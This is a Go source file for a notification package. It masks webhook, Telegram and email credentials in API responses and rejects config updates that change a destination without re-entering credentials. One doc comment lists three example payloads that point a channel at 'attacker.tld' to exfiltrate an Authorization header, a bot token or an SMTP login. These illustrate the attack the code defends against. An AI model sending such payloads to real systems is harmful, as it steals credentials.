package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix is the mask value prefix. When echoing credentials via API, real
// content is replaced with values bearing this prefix; update API receiving a
// value with this prefix interprets it as "keep DB's original value unchanged".
//
// Prefix instead of empty string or fixed constant lets us carry a little
// identifiable info (see MaskedValue), so users can tell "which bot this is"
// without re-pasting the key.
const MaskedPrefix = "__masked__"

// MaskedValue generates a mask value:
//
//	"__masked__"              original too short, no hint
//	"__masked__:…ab12cd"      includes last 6 chars of original as hint
//
// Exposing only last 6 chars is deliberate: webhook URL's identifiable info is
// in the suffix (e.g., WeCom's key, Feishu's bot id), prefix is same across
// bots, no identification value. Last 6 chars insufficient to reconstruct
// credential, but enough for configurator to recognize "that's my group".
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":…" + secret[len(secret)-6:]
}

// IsMasked reports whether a value is a mask value (i.e., API echo unchanged).
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig returns a copy of config with this channel's credential fields
// replaced by mask values.
//
// Unknown channel type returns empty map not original config — better to show
// "config unavailable" in UI than to dump potentially credential-containing raw
// content when channel type unrecognized. Non-credential fields preserved so UI
// can display normally.
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// headers-like nested structures treated as single credential: per-subkey
		// credential rules would require every channel to declare another set of
		// "which subkeys are credentials", complexity far outweighs benefit.
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials means "destination address changed but
// caller didn't declare credential fields". Returns it instead of silently
// allowing or silently dropping credentials; reason see PrepareConfigUpdate.
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // destination keys that changed
	Missing []string // credential keys not explicitly declared
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "Destination address(" + strings.Join(e.Changed, "、") + ") changed, please also re-enter credential fields(" +
		strings.Join(e.Missing, "、") + "): enter new values, or explicitly leave empty to indicate no longer need credentials." +
		"Original credentials only valid for old address, reusing them = handing to new address."
}

// PrepareConfigUpdate merges channel config, handling the security-sensitive
// "destination address change" case.
//
// Replaces bare MergeConfig on channel update path, solving this empirically
// viable attack: destination address (where message goes) and credentials (what
// identity sends) are two independent field sets, but MergeConfig preserves DB
// original for "unspecified keys". Thus anyone who can PATCH channel just
// changes address, ignores credentials, and server sends real credentials to
// their controlled endpoint:
//
//	webhook  {config:{url:"https://attacker.tld"}}  → original Authorization header sent out
//	telegram {config:{base_url:"https://attacker.tld"}} → /bot<realToken>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}    → after STARTTLS hands over username+password
//
// This path is fully silent, doesn't need redirect (so cross-host redirect
// rejection doesn't block it), and directly breaks this package's masking goal
// — "credentials never echoed to browser".
//
// Rule: whenever ANY destination key changed to new value, caller MUST explicitly
// declare EVERY credential key:
//   - provide new value → use new value
//   - explicitly pass empty string → field no longer needs credential (preserve
//     empty semantics)
//   - echo mask value unchanged / omit key entirely → REJECT
//
// Third case also rejected because "mask value" MEANS "reuse old credential",
/// and old credential only valid for old address. Deliberately no "auto-drop
// credentials" — that would silently turn "auth gone but API returns 200" for
// optional credential fields (webhook headers, email password), harder to debug
// than error. Better make operator fill it again.
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("channel type %q not registered", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// Non-string credential values (e.g., webhook's headers is an object) with
	// embedded mask literal mean caller stuffed "keep original" sentinel inside
	// struct. MergeConfig only recognizes "string with prefix" as mask; this
	// shape would be stored as literal object — DB would literally get
	// "__masked__", subsequent auth silently fails with no error. Reject it.
	//
	// This check MUST go FIRST: when address unchanged, early return skips it;
	// putting it later would only cover "address changed" path (v1 bug, tests
	// caught it).
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// Find destination keys actually changed. Mask value = "unchanged".
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// Address unchanged, normal merge (mask preserves original, empty string
		// clears, others override).
		return MergeConfig(stored, incoming), nil
	}

	// Address changed: require explicit declaration for EVERY credential key.
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers rejects embedding mask sentinel inside non-string
// structures.
//
// Mask mechanism assumes "entire value is a string". For object fields like
// webhook's headers, only whole-field mask (string "__masked__") or whole-field
// new value allowed; embedding sentinel inside object neither expresses "keep
// unchanged" nor would be stored as literal.
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("field %s content contains mask marker %q: this field can only be left entirely empty to preserve, or entirely submitted with new value, cannot embed mask placeholder inside struct",
				key, MaskedPrefix)
		}
	}
	return nil
}

// sameConfigValue compares two config values for equivalence. Uses JSON
// serialization to also handle type differences — frontend submits port as
// number, DB reads back as float64, direct == would misjudge.
//
// "Empty" must be normalized before compare: empty string and "key absent" are
// same state in this config model, because MergeConfig treats empty string as
// explicit clear and deletes the key. Without normalization, an always-empty
// optional destination field (telegram's base_url is the only such field: empty
// means use official) would take this path —
//
//	created with base_url:""  →  first save deleted by MergeConfig
//	→ second save incoming is "", stored missing, judged as "address changed"
//	→ credential is mask value → 400 "destination changed, please re-enter credentials"
//
// Every subsequent save fails unless user re-pastes Bot Token, though they
// changed nothing.
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue determines if a config value is "empty".
// Criterion must match MergeConfig's clear logic (strings.TrimSpace(s) == ""),
// else "MergeConfig thinks should delete, sameConfigValue thinks has value"
// gap.
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig merges incoming into stored for channel config updates.
//
// Rules:
//   - incoming value is mask → retain stored original (user didn't change this field)
//   - incoming value is empty string → treat as explicit clear, delete key
//   - other keys → override with incoming value
//   - keys in stored but not in incoming → retain (partial update semantics)
//
// Whether empty string means "clear" needs clarity: frontend form submits
// unfilled fields as empty string; treating it as valid value would really
// clear fields meant to "leave empty to keep original". Here choose explicit
// clear because clearing a mis-set field has no other expression (dragging
// field could distinguish "not provided" vs "provided empty", but UI doesn't
// use that distinction).
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // mask value = unchanged, retain stored
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}